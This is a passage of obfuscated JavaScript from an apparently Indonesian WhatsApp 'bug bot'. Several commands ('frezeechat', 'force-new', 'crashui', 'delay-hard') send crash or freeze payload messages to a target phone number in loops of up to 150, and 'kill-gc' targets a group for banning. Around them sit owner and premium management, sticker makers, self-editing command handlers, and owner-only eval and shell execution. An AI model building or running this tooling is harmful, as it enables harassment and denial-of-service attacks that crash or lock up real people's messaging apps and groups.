            await _0x33a8ff(1500);
            await _0x4d7770(_0x3c35df);
            await _0x33a8ff(1500);
            console.log("[36mSuccess !! bug to : " + _0x11b683 + "[0m");
          }
        }
        break;
      case "frezeechat":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!_0x533a9d) {
            return _0x499933.reply("*Example: " + (_0x1b560e + _0x242dc7) + " 628xxx*");
          }
          let _0x3f25e2 = _0x533a9d.replace(/[^0-9]/g, "");
          if (_0x3f25e2.startsWith("0")) {
            return _0x499933.reply("*! Number starts with 0. Replace with country code *\n_Example: " + (_0x1b560e + _0x242dc7) + " 628xxx_");
          }
          let _0xebdb7e = _0x3f25e2 + "@s.whatsapp.net";
          _0x499933.reply("⌜ 𝐋𝐄𝐕𝐈𝐎𝐑 ⌟\n𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 ϟ *" + _0x3f25e2 + "*\n𖥂 𝐒𝐓𝐀𝐓𝐔𝐒 ϟ *Successfully*\n𖥂 𝐏𝐀𝐘𝐋𝐎𝐀𝐃 ϟ *Execute Successfully*\n\n√ Mission Complete, Please Pause 1-5Min After Using This Feature.");
          for (let _0x40c22a = 0; _0x40c22a < 150; _0x40c22a++) {
            await _0x324187(_0x444ab6, _0xebdb7e);
            await _0x33a8ff(1500);
            console.log("[36mSuccess !! bug to : " + _0x3f25e2 + "[0m");
          }
        }
        break;
      case "force-new":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!_0x533a9d) {
            return _0x499933.reply("*Example: " + (_0x1b560e + _0x242dc7) + " 628xxx*");
          }
          let _0x4d916a = _0x533a9d.replace(/[^0-9]/g, "");
          if (_0x4d916a.startsWith("0")) {
            return _0x499933.reply("*! Number starts with 0. Replace with country code *\n_Example: " + (_0x1b560e + _0x242dc7) + " 628xxx_");
          }
          let _0x54ecbb = _0x4d916a + "@s.whatsapp.net";
          _0x499933.reply("⌜ 𝐋𝐄𝐕𝐈𝐎𝐑 ⌟\n𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 ϟ *" + _0x4d916a + "*\n𖥂 𝐒𝐓𝐀𝐓𝐔𝐒 ϟ *Successfully*\n𖥂 𝐏𝐀𝐘𝐋𝐎𝐀𝐃 ϟ *Execute Successfully*\n\n√ Mission Complete, Please Pause 1-5Min After Using This Feature.");
          for (let _0x1882dc = 0; _0x1882dc < 100; _0x1882dc++) {
            await _0x11781d(_0x444ab6, _0x54ecbb);
            await _0x33a8ff(1500);
            console.log("[36mSuccess !! bug to : " + _0x4d916a + "[0m");
          }
        }
        break;
      case "crashui":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!_0x533a9d) {
            return _0x499933.reply("*Example: " + (_0x1b560e + _0x242dc7) + " 628xxx*");
          }
          let _0x1a23d8 = _0x533a9d.replace(/[^0-9]/g, "");
          if (_0x1a23d8.startsWith("0")) {
            return _0x499933.reply("*! Number starts with 0. Replace with country code *\n_Example: " + (_0x1b560e + _0x242dc7) + " 628xxx_");
          }
          let _0x15512c = _0x1a23d8 + "@s.whatsapp.net";
          _0x499933.reply("⌜ 𝐋𝐄𝐕𝐈𝐎𝐑 ⌟\n𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 ϟ *" + _0x1a23d8 + "*\n𖥂 𝐒𝐓𝐀𝐓𝐔𝐒 ϟ *Successfully*\n𖥂 𝐏𝐀𝐘𝐋𝐎𝐀𝐃 ϟ *Execute Successfully*\n\n√ Mission Complete, Please Pause 1-5Min After Using This Feature.");
          for (let _0x4710f6 = 0; _0x4710f6 < 50; _0x4710f6++) {
            await _0x550e2c(_0x444ab6, _0x15512c);
            await _0x33a8ff(1500);
            await _0x5c154f(_0x444ab6, _0x15512c);
            await _0x33a8ff(1000);
            console.log("[36mSuccess !! bug to : " + _0x1a23d8 + "[0m");
          }
        }
        break;
      case "delay-hard":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!_0x533a9d) {
            return _0x499933.reply("*Example: " + (_0x1b560e + _0x242dc7) + " 628xxx*");
          }
          let _0x34c10c = _0x533a9d.replace(/[^0-9]/g, "");
          if (_0x34c10c.startsWith("0")) {
            return _0x499933.reply("*! Number starts with 0. Replace with country code *\n_Example: " + (_0x1b560e + _0x242dc7) + " 628xxx_");
          }
          let _0x5157a1 = _0x34c10c + "@s.whatsapp.net";
          _0x499933.reply("⌜ 𝐋𝐄𝐕𝐈𝐎𝐑 ⌟\n𖥂 𝐓𝐀𝐑𝐆𝐄𝐓 ϟ *" + _0x34c10c + "*\n𖥂 𝐒𝐓𝐀𝐓𝐔𝐒 ϟ *Successfully*\n𖥂 𝐏𝐀𝐘𝐋𝐎𝐀𝐃 ϟ *Execute Successfully*\n\n√ Mission Complete, Please Pause 1-5Min After Using This Feature.");
          for (let _0x7b0624 = 0; _0x7b0624 < 100; _0x7b0624++) {
            await _0x1b6087(_0x5157a1);
            await _0x33a8ff(800);
            await _0xc52069(_0x5157a1);
            await _0x33a8ff(800);
            console.log("[36mSuccess !! bug to : " + _0x34c10c + "[0m");
          }
        }
        break;
      case "kill-gc":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          if (!text) {
            let _0x30bc9f = "❌ *Format Salah! Masukkan JID group.*\n\n";
            _0x30bc9f += "*📌 PANDUAN MENCARI ID GRUP:*\n";
            _0x30bc9f += "1. Gunakan *" + _0x1b560e + "listgrup* untuk melihat daftar ID semua grup yang dimasuki bot.\n";
            _0x30bc9f += "2. Gunakan *" + _0x1b560e + "cekidgc <link_grup>* untuk mengecek ID grup menggunakan link tautan WhatsApp.\n\n";
            _0x30bc9f += "*⚠️ SYARAT PENTING:*\n";
            _0x30bc9f += "Bot *WAJIB* sudah berada/masuk di dalam grup target sebelum fitur ini bisa digunakan!\n\n";
            _0x30bc9f += "*💡 Contoh Penggunaan:*\n";
            _0x30bc9f += _0x1b560e + _0x242dc7 + " 120363xxxxxxxx@g.us";
            return _0x499933.reply(_0x30bc9f);
          }
          const _0x115ee0 = text.trim();
          if (!_0x115ee0.endsWith("@g.us")) {
            return _0x499933.reply("❌ Target harus berupa JID group (berakhiran @g.us)");
          }
          try {
            await _0x499933.reply("🔄 Memproses target:\n" + _0x115ee0);
            await _0x4ca510(_0x115ee0);
            await _0x499933.reply("✅ *BERHASIL*\n\n" + ("🎯 Target: " + _0x115ee0));
          } catch (_0x7a3681) {
            console.error("BAN GROUP ERROR:", _0x7a3681);
            await _0x499933.reply("❌ *GAGAL*\n\n" + ("" + (_0x7a3681?.message || _0x7a3681)));
          }
        }
        break;
      case "addowner":
      case "addown":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Example: " + (_0x1b560e + _0x242dc7) + " 628xxx");
          }
          let _0x1fb830 = toJid(_0x533a9d);
          if (_0x4ac440.includes(_0x1fb830)) {
            return _0x4e3b4b("Nomor sudah menjadi owner");
          }
          _0x4ac440.push(_0x1fb830);
          fs.writeFileSync("./database/owner.json", JSON.stringify(_0x4ac440, null, 2));
          _0x4e3b4b("Berhasil menambah owner: " + _0x1fb830);
        }
        break;
      case "delowner":
      case "delown":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Example: " + (_0x1b560e + _0x242dc7) + " 628xxx");
          }
          let _0x21bc37 = toJid(_0x533a9d);
          if (!_0x4ac440.includes(_0x21bc37)) {
            return _0x4e3b4b("Nomor tersebut bukan owner");
          }
          let _0x2e4fd5 = _0x4ac440.indexOf(_0x21bc37);
          _0x4ac440.splice(_0x2e4fd5, 1);
          fs.writeFileSync("./database/owner.json", JSON.stringify(_0x4ac440, null, 2));
          _0x4e3b4b("Berhasil menghapus owner: " + _0x21bc37);
        }
        break;
      case "addpremium":
      case "addprem":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Hanya owner yang bisa menggunakan perintah ini!");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Penggunaan: " + (_0x1b560e + _0x242dc7) + " 62xxx");
          }
          let _0x4f0494 = toJid(_0x533a9d);
          if (_0x167d51.includes(_0x4f0494)) {
            return _0x4e3b4b("Sudah premium");
          }
          _0x167d51.push(_0x4f0494);
          fs.writeFileSync("./database/premium.json", JSON.stringify(_0x167d51, null, 2));
          _0x4e3b4b("Pengguna " + _0x4f0494 + " berhasil ditambahkan ke Premium!");
        }
        break;
      case "delpremium":
      case "delprem":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Hanya owner yang bisa menggunakan perintah ini!");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Penggunaan: " + (_0x1b560e + _0x242dc7) + " 62xxx");
          }
          let _0x3ac08f = toJid(_0x533a9d);
          if (!_0x167d51.includes(_0x3ac08f)) {
            return _0x4e3b4b("Nomor tersebut tidak ada di daftar premium");
          }
          let _0x5d8f17 = _0x167d51.indexOf(_0x3ac08f);
          _0x167d51.splice(_0x5d8f17, 1);
          fs.writeFileSync("./database/premium.json", JSON.stringify(_0x167d51, null, 2));
          _0x4e3b4b("Pengguna " + _0x3ac08f + " berhasil dihapus dari Premium!");
        }
        break;
      case "ping":
        {
          const _0x51a498 = performance.now();
          const _0x26fdb4 = (os.totalmem() / Math.pow(1024, 3)).toFixed(2) + " GB";
          const _0xae396 = (os.freemem() / Math.pow(1024, 3)).toFixed(2) + " GB";
          const _0x650848 = "server information\n\n> CPU : *" + os.cpus().length + " Core, " + os.cpus()[0].model + "*\n> Uptime : *" + Math.floor(os.uptime() / 86400) + " days*\n> Ram : *" + _0xae396 + "/" + _0x26fdb4 + "*\n> Speed : *" + (performance.now() - _0x51a498).toFixed(5) + " ms*";
          const _0x333877 = {
            text: _0x650848
          };
          const _0x1a2b3c = (_0x499933.chat && _0x499933.chat.indexOf("@lid") !== -1 && _0x499933.key && _0x499933.key.remoteJidAlt && _0x499933.key.remoteJidAlt.indexOf("@s.whatsapp.net") !== -1) ? _0x499933.key.remoteJidAlt : _0x499933.chat;
          console.log("[AXIOM-DIAG] ping chat=" + _0x499933.chat + " sender=" + _0x499933.sender + " alt=" + (_0x499933.key && _0x499933.key.remoteJidAlt) + " target=" + _0x1a2b3c);
          _0x444ab6.sendMessage(_0x1a2b3c, _0x333877).then(() => console.log("[AXIOM-REPLY] .ping dibalas (server info) ke " + _0x1a2b3c)).catch(e => console.log("[AXIOM-REPLY] .ping GAGAL terkirim:", e && e.message ? e.message : e));
        }
        break;
      case "public":
        {
          if (!_0x5461a5) {
            return;
          }
          _0x499933.reply("succes change status to public");
          _0x444ab6.public = true;
        }
        break;
      case "self":
        {
          if (!_0x5461a5) {
            return;
          }
          _0x499933.reply("succes change status to self");
          _0x444ab6.public = false;
        }
        break;
      case "restartbot":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          const _0x28ab49 = await _0xa1d691();
          await _0x4e3b4b(_0x28ab49);
        }
        break;
      case "addowner":
      case "addown":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Example: " + (_0x1b560e + _0x242dc7) + " 628xxx");
          }
          let _0x26494e = toJid(_0x533a9d);
          if (_0x4ac440.includes(_0x26494e)) {
            return _0x4e3b4b("User sudah menjadi owner");
          }
          _0x4ac440.push(_0x26494e);
          fs.writeFileSync("./database/owner.json", JSON.stringify(_0x4ac440, null, 2));
          _0x4e3b4b("Berhasil menambahkan owner\n\nUser: " + _0x26494e);
        }
        break;
      case "delowner":
      case "delown":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Example: " + (_0x1b560e + _0x242dc7) + " 628xxx");
          }
          let _0x5cfc1e = toJid(_0x533a9d);
          if (!_0x4ac440.includes(_0x5cfc1e)) {
            return _0x4e3b4b("User tidak ada di database owner");
          }
          _0x4ac440.splice(_0x4ac440.indexOf(_0x5cfc1e), 1);
          fs.writeFileSync("./database/owner.json", JSON.stringify(_0x4ac440, null, 2));
          _0x4e3b4b("Berhasil menghapus owner\n\nUser: " + _0x5cfc1e);
        }
        break;
      case "listowner":
      case "listown":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (_0x4ac440.length < 1) {
            return _0x4e3b4b("Database owner kosong");
          }
          let _0x18bf1e = "*LIST OWNER*\n\n";
          for (let _0x1960c8 of _0x4ac440) {
            _0x18bf1e += "- @" + _0x1960c8.split("@")[0] + "\n";
          }
          const _0x116b8b = {
            text: _0x18bf1e,
            mentions: _0x4ac440
          };
          _0x444ab6.sendMessage(_0x499933.chat, _0x116b8b, {
            quoted: _0x499933
          });
        }
        break;
      case "addpremium":
      case "addprem":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Example: " + (_0x1b560e + _0x242dc7) + " 628xxx");
          }
          let _0x153945 = toJid(_0x533a9d);
          if (_0x167d51.includes(_0x153945)) {
            return _0x4e3b4b("User sudah premium");
          }
          _0x167d51.push(_0x153945);
          fs.writeFileSync("./database/premium.json", JSON.stringify(_0x167d51, null, 2));
          _0x4e3b4b("Berhasil menambahkan premium\n\nUser: " + _0x153945);
        }
        break;
      case "delpremium":
      case "delprem":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (!_0x533a9d) {
            return _0x4e3b4b("Example: " + (_0x1b560e + _0x242dc7) + " 628xxx");
          }
          let _0x346fef = toJid(_0x533a9d);
          if (!_0x167d51.includes(_0x346fef)) {
            return _0x4e3b4b("User tidak ada di database premium");
          }
          _0x167d51.splice(_0x167d51.indexOf(_0x346fef), 1);
          fs.writeFileSync("./database/premium.json", JSON.stringify(_0x167d51, null, 2));
          _0x4e3b4b("Berhasil menghapus premium\n\nUser: " + _0x346fef);
        }
        break;
      case "listpremium":
      case "listprem":
        {
          if (!_0x5461a5) {
            return _0x4e3b4b("Only owner");
          }
          if (_0x167d51.length < 1) {
            return _0x4e3b4b("Database premium kosong");
          }
          let _0x10d5c1 = "*LIST PREMIUM*\n\n";
          for (let _0x4f5224 of _0x167d51) {
            _0x10d5c1 += "- @" + _0x4f5224.split("@")[0] + "\n";
          }
          const _0x5c3e7e = {
            text: _0x10d5c1,
            mentions: _0x167d51
          };
          _0x444ab6.sendMessage(_0x499933.chat, _0x5c3e7e, {
            quoted: _0x499933
          });
        }
        break;
      case "cekidch":
      case "idch":
        {
          if (!text) {
            return _0x499933.reply(example("linkchnya"));
          }
          if (!text.includes("https://whatsapp.com/channel/")) {
            return _0x499933.reply("❌ Link tautan tidak valid");
          }
          try {
            let _0x50a3bb = text.split("https://whatsapp.com/channel/")[1];
            let _0x45cec6 = await _0x444ab6.newsletterMetadata("invite", _0x50a3bb);
            let _0x523204 = ("\n*✅ Data Channel Berhasil Didapatkan*\n\n🆔 ID: " + _0x45cec6.id + "\n👥 Nama: " + _0x45cec6.name + "\n📊 Total Pengikut: " + _0x45cec6.subscribers + "\n📌 Status: " + _0x45cec6.state + "\n✔️ Verified: " + (_0x45cec6.verification == "VERIFIED" ? "Terverifikasi ✅" : "Tidak ❌") + "\n").trim();
            const _0x47a86c = {
              text: _0x523204
            };
            let _0x5b9885 = await generateWAMessageFromContent(_0x499933.chat, {
              viewOnceMessage: {
                message: {
                  interactiveMessage: proto.Message.InteractiveMessage.create({
                    body: proto.Message.InteractiveMessage.Body.create(_0x47a86c),
                    nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                      buttons: [{
                        name: "cta_copy",
                        buttonType: 7,
                        buttonParamsJson: JSON.stringify({
                          display_text: "📋 Copy ID",
                          copy_code: _0x45cec6.id
                        })
                      }, {
                        name: "cta_copy",
                        buttonType: 7,
                        buttonParamsJson: JSON.stringify({
                          display_text: "👥 Copy Nama",
                          copy_code: _0x45cec6.name
                        })
                      }, {
                        name: "cta_copy",
                        buttonType: 7,
                        buttonParamsJson: JSON.stringify({
                          display_text: "📊 Copy Pengikut",
                          copy_code: _0x45cec6.subscribers.toString()
                        })
                      }]
                    })
                  })
                }
              }
            }, {
              userJid: _0x499933.chat,
              quoted: _0x499933
            });
            await _0x444ab6.relayMessage(_0x499933.chat, _0x5b9885.message, {
              messageId: _0x5b9885.key.id
            });
          } catch (_0x1423cb) {
            console.error(_0x1423cb);
            _0x499933.reply("❌ Gagal mengambil data channel.");
          }
        }
        break;
      case "cekidgc":
        {
          if (!text) {
            return _0x499933.reply("Masukkan link grup!\nContoh: " + (_0x1b560e + _0x242dc7) + " https://chat.whatsapp.com/xxxxxxxxxxxxxxxxxxxxxx");
          }
          let _0x39e921 = /chat.whatsapp.com\/([0-9A-Za-z]{20,24})/i;
          let [_0x4daba0, _0x344c34] = text.match(_0x39e921) || [];
          if (!_0x344c34) {
            return _0x499933.reply("Link grup WhatsApp tidak valid!");
          }
          try {
            let _0x2f7997 = await _0x444ab6.groupGetInviteInfo(_0x344c34);
            let _0x445346 = "\n *乂 Info Group Chat*\n\n";
            _0x445346 += "* *ID :* " + _0x2f7997.id + "\n";
            _0x445346 += "* *Nama :* " + _0x2f7997.subject + "\n";
            _0x445346 += "* *Member :* " + (_0x2f7997.size || (_0x2f7997.participants ? _0x2f7997.participants.length : "Tidak diketahui")) + "\n";
            _0x445346 += "* *Status :* " + (_0x2f7997.announce === false ? "Terbuka" : "Hanya Admin") + "\n";
            _0x445346 += "* *Pembuat :* " + (_0x2f7997.owner ? _0x2f7997.owner.split("@")[0] : _0x2f7997.subjectOwner ? _0x2f7997.subjectOwner.split("@")[0] : "Tidak diketahui") + "\n";
            return _0x499933.reply(_0x445346);
          } catch (_0x53d614) {
            return _0x499933.reply("Gagal mengambil info grup. Pastikan link masih aktif dan valid!");
          }
        }
        break;
      case "addcase":
        {
          if (!_0x5461a5) {
            return _0x499933.reply(mess.owner);
          }
          if (!text) {
            return _0x499933.reply("Contoh: " + (_0x1b560e + _0x242dc7) + " *casenya*");
          }
          const _0x431dcc = path.join(__dirname, "Axiom.js");
          const _0x554f0a = text + "\n\n";
          const _0x42ce17 = (_0x2bf949, _0x1eb739) => {
            const _0x9661e7 = _0x2bf949.lastIndexOf("default:");
            if (_0x9661e7 !== -1) {
              const _0x1a7481 = _0x2bf949.slice(0, _0x9661e7) + _0x1eb739 + _0x2bf949.slice(_0x9661e7);
              const _0x2e1ad7 = {
                success: true,
                kodeBaruLengkap: _0x1a7481
              };
              return _0x2e1ad7;
            } else {
              return {
                success: false,
                message: "Tidak dapat menemukan case default di dalam file!"
              };
            }
          };
          fs.readFile(_0x431dcc, "utf8", (_0x5aac74, _0x30a63d) => {
            if (_0x5aac74) {
              console.error("Terjadi kesalahan saat membaca file:", _0x5aac74);
              return _0x499933.reply("Terjadi kesalahan saat membaca file: " + _0x5aac74.message);
            }
            const _0x134dca = _0x42ce17(_0x30a63d, _0x554f0a);
            if (_0x134dca.success) {
              fs.writeFile(_0x431dcc, _0x134dca.kodeBaruLengkap, "utf8", _0x70b3f8 => {
                if (_0x70b3f8) {
                  console.error("Terjadi kesalahan saat menulis file:", _0x70b3f8);
                  return _0x499933.reply("Terjadi kesalahan saat menulis file: " + _0x70b3f8.message);
                } else {
                  console.log("Sukses menambahkan case baru:");
                  console.log(_0x554f0a);
                  return _0x499933.reply("Sukses menambahkan case!");
                }
              });
            } else {
              console.error(_0x134dca.message);
              return _0x499933.reply(_0x134dca.message);
            }
          });
        }
        break;
      case "delcase":
        {
          if (!_0x5461a5) {
            return _0x499933.reply(mess.owner);
          }
          if (!text) {
            return _0x499933.reply("Contoh: " + (_0x1b560e + _0x242dc7) + " *nama_case*");
          }
          const _0x4b2cb0 = require("fs").promises;
          async function _0x13adf8(_0x28f8c1, _0x4bbde4) {
            try {
              let _0x59501a = await _0x4b2cb0.readFile(_0x28f8c1, "utf8");
              const _0x2a913d = new RegExp("case\\s+\"" + _0x4bbde4 + "\":[\\s\\S]*?break", "g");
              if (!_0x2a913d.test(_0x59501a)) {
                return _0x499933.reply("Case \"" + _0x4bbde4 + "\" tidak ditemukan.");
              }
              let _0x5e071c = _0x59501a.replace(_0x2a913d, "");
              await _0x4b2cb0.writeFile(_0x28f8c1, _0x5e071c, "utf8");
              return _0x499933.reply("Berhasil menghapus case \"" + _0x4bbde4 + "\".");
            } catch (_0x5952ea) {
              console.error(_0x5952ea);
              return _0x499933.reply("Terjadi kesalahan saat menghapus case.");
            }
          }
          let _0x3a128c = path.join(__dirname, "Axiom.js");
          _0x13adf8(_0x3a128c, text.trim());
          break;
        }
      case "editcase":
        {
          if (!_0x5461a5) {
            return _0x499933.reply(mess.owner);
          }
          if (!text.includes("|")) {
            return _0x499933.reply("Contoh: " + (_0x1b560e + _0x242dc7) + " menu|menu2");
          }
          const [_0xee3959, _0x5ec9e1] = text.split("|").map(_0x5482f7 => _0x5482f7.trim());
          if (!_0xee3959 || !_0x5ec9e1) {
            return _0x499933.reply("Format salah!\nContoh: " + (_0x1b560e + _0x242dc7) + " menu|menu2");
          }
          const _0x5470ac = path.join(__dirname, "Axiom.js");
          fs.readFile(_0x5470ac, "utf8", (_0x346dd1, _0x29a15e) => {
            if (_0x346dd1) {
              console.error("Terjadi kesalahan saat membaca file:", _0x346dd1);
              return _0x499933.reply("Terjadi kesalahan saat membaca file: " + _0x346dd1.message);
            }
            const _0x2e3e45 = new RegExp("case\\s+\"" + _0xee3959 + "\"\\s*:", "g");
            if (!_0x2e3e45.test(_0x29a15e)) {
              return _0x499933.reply("Case \"" + _0xee3959 + "\" tidak ditemukan di dalam file!");
            }
            const _0x14fc72 = _0x29a15e.replace(_0x2e3e45, "case \"" + _0x5ec9e1 + "\":");
            fs.writeFile(_0x5470ac, _0x14fc72, "utf8", _0x1a4928 => {
              if (_0x1a4928) {
                console.error("Terjadi kesalahan saat menulis file:", _0x1a4928);
                return _0x499933.reply("Terjadi kesalahan saat menulis file: " + _0x1a4928.message);
              } else {
                console.log("Sukses mengubah case " + _0xee3959 + " menjadi " + _0x5ec9e1);
                return _0x499933.reply("✅ Sukses! Case `" + _0xee3959 + "` sudah diubah ke `" + _0x5ec9e1 + "`");
              }
            });
          });
        }
        break;
      case "getcase":
        {
          if (!_0x5461a5) {
            return _0x499933.reply(mess.owner);
          }
          if (!text) {
            return _0x499933.reply("Contoh: " + (_0x1b560e + _0x242dc7) + " menu");
          }
          const _0x956f3b = _0x12733b => {
            try {
              return "case " + ("\"" + _0x12733b + "\"") + fs.readFileSync(path.join(__dirname, "Axiom.js")).toString().split("case \"" + _0x12733b + "\"")[1].split("break")[0] + "break";
            } catch (_0x12f9fc) {
              throw _0x12f9fc;
            }
          };
          try {
            const _0x5063eb = _0x956f3b(text);
            _0x499933.reply("" + _0x5063eb);
          } catch (_0x10f4e1) {
            return _0x499933.reply("Case *" + text + "* tidak ditemukan");
          }
        }
        break;
      case "bratanime":
      case "animebrat":
        {
          if (!text) {
            return _0x499933.reply("Masukkan teks! Contoh: " + (_0x1b560e + _0x242dc7) + " Hai");
          }
          try {
            const _0x4fd6be = "https://api.nexray.web.id/maker/bratanime?text=" + encodeURIComponent(text);
            const _0x69a2f8 = {
              packname: "Brat Anime Sticker",
              author: botName
            };
            await _0x444ab6.sendImageAsSticker(_0x499933.chat, _0x4fd6be, _0x499933, _0x69a2f8);
          } catch (_0x32c4b5) {
            console.error(_0x32c4b5);
            _0x499933.reply("❌ Gagal membuat sticker brat anime.");
          }
        }
        break;
      case "bratcewe":
      case "bratcewek":
        {
          if (!text) {
            return _0x499933.reply(" *ʙʀᴀᴛ cᴇᴡᴇᴋ sᴛɪᴄᴋᴇʀ*\n\n> Masukkan teks\n\n`Contoh: " + (_0x1b560e + _0x242dc7) + " Hai semua`");
          }
          try {
            const _0x363d1c = "https://api.deline.web.id/maker/cewekbrat?text=" + encodeURIComponent(text);
            const _0x8374cc = {
              packname: "Brat Cewek Sticker",
              author: botName
            };
            await _0x444ab6.sendImageAsSticker(_0x499933.chat, _0x363d1c, _0x499933, _0x8374cc);
          } catch (_0x358109) {
            console.error(_0x358109);
            _0x499933.reply("❌ Gagal membuat sticker brat cewek.");
          }
        }
        break;
      case "bratbahlil":
        {
          if (!text) {
            return _0x499933.reply("🖼️ *BRAT BAHLIL*\n\nMasukkan teks terlebih dahulu\n\nContoh:\n" + (_0x1b560e + _0x242dc7 + " Hai semua"));
          }
          try {
            await _0x444ab6.sendMessage(_0x499933.chat, {
              react: {
                text: "🕕",
                key: _0x499933.key
              }
            });
            const _0x2052b9 = "https://api.ourin.my.id/api/bratbahlil?text=" + encodeURIComponent(text);
            const _0x3a6f80 = {
              packname: "By " + botName,
              author: developerName
            };
            await _0x444ab6.sendImageAsSticker(_0x499933.chat, _0x2052b9, _0x499933, _0x3a6f80);
            await _0x444ab6.sendMessage(_0x499933.chat, {
              react: {
                text: "✅",
                key: _0x499933.key
              }
            });
          } catch (_0x218677) {
            console.error(_0x218677);
            await _0x444ab6.sendMessage(_0x499933.chat, {
              react: {
                text: "❌",
                key: _0x499933.key
              }
            });
            _0x499933.reply("❌ Gagal membuat sticker brat bahlil");
          }
        }
        break;
      case "bratpatrick":
        {
          if (!text) {
            return _0x499933.reply("🖼️ *BRAT PATRICK*\n\n> Masukkan teks\n\nContoh:\n" + (_0x1b560e + _0x242dc7) + " Hai semua");
          }
          try {
            const _0x1ef0b2 = "https://api.ourin.my.id/api/bratpatrick?text=" + encodeURIComponent(text);
            const _0xe983b9 = {
              packname: "Brat Patrick",
              author: "By " + botName
            };
            await _0x444ab6.sendImageAsSticker(_0x499933.chat, _0x1ef0b2, _0x499933, _0xe983b9);
          } catch (_0x4ad29b) {
            console.log(_0x4ad29b);
            _0x499933.reply("Gagal membuat sticker brat patrick");
          }
        }
        break;
      case "bratsquidward":
        {
          if (!text) {
            return _0x499933.reply("🖼️ *BRAT SQUIDWARD*\n\n> Masukkan teks\n\nContoh:\n" + (_0x1b560e + _0x242dc7) + " Hai semua");
          }
          try {
            const _0x2f459c = "https://api.ourin.my.id/api/bratsquidward?text=" + encodeURIComponent(text);
            const _0xcf76c2 = {
              packname: "Brat Squidward",
              author: "By " + botName
            };
            await _0x444ab6.sendImageAsSticker(_0x499933.chat, _0x2f459c, _0x499933, _0xcf76c2);
          } catch (_0x323a88) {
            console.log(_0x323a88);
            _0x499933.reply("Gagal membuat sticker brat squidward");
          }
        }
        break;
      case "listgrup":
        {
          if (!_0x2d4bf6 && !_0x5461a5) {
            return _0x4e3b4b("No Access");
          }
          let _0x2c086d = "\n *乂 List all group chat*\n";
          let _0x220d17 = await _0x444ab6.groupFetchAllParticipating();
          let _0x171341 = Object.values(_0x220d17);
          _0x2c086d += "\n* *Total group :* " + _0x171341.length + "\n";
          for (const _0x3fa1b8 of _0x171341) {
            _0x2c086d += "\n* *ID :* " + _0x3fa1b8.id + "\n* *Nama :* " + _0x3fa1b8.subject + "\n* *Member :* " + _0x3fa1b8.participants.length + "\n* *Status :* " + (_0x3fa1b8.announce == false ? "Terbuka" : "Hanya Admin") + "\n* *Pembuat :* " + (_0x3fa1b8?.subjectOwner ? _0x3fa1b8?.subjectOwner.split("@")[0] : "Sudah Keluar") + "\n";
          }
          return _0x499933.reply(_0x2c086d);
        }
        break;
      default:
        if (_0x57b686.startsWith("<")) {
          if (!_0x5461a5) {
            return;
          }
          try {
            const _0x5d1082 = await eval("(async () => " + _0x533a9d + ")()");
            await _0x499933.reply("" + (typeof _0x5d1082 === "string" ? _0x5d1082 : JSON.stringify(_0x5d1082, null, 4)));
          } catch (_0x21c8af) {
            await _0x499933.reply("Error: " + String(_0x21c8af));
          }
        }
        if (_0x2bd6fd.startsWith(">")) {
          if (!_0x5461a5) {
            return;
          }
          try {
            let _0x37c6ff = await eval(_0x533a9d);
            if (typeof _0x37c6ff !== "string") {
              _0x37c6ff = util.inspect(_0x37c6ff);
            }
            await _0x499933.reply(_0x37c6ff);
          } catch (_0x331a30) {
            await _0x499933.reply("Error: " + String(_0x331a30));
          }
        }
        if (_0x2bd6fd.startsWith("$")) {
          if (!_0x5461a5) {
            return;
          }
          exec(_0x533a9d, (_0x5d82d4, _0x4e1f1a) => {
            if (_0x5d82d4) {
              return _0x499933.reply(_0x5d82d4.toString());
            }
            if (_0x4e1f1a) {
              return _0x499933.reply(_0x4e1f1a.toString());
            }
          });
        }
    }
  } catch (_0x31ac7c) {
    console.log(_0x31ac7c);
  }
};
let file = require.resolve(__filename);
fs.watchFile(file, () => {
  fs.unwatchFile(file);
  console.log("Update " + __filename);
  delete require.cache[file];
  require(file);
});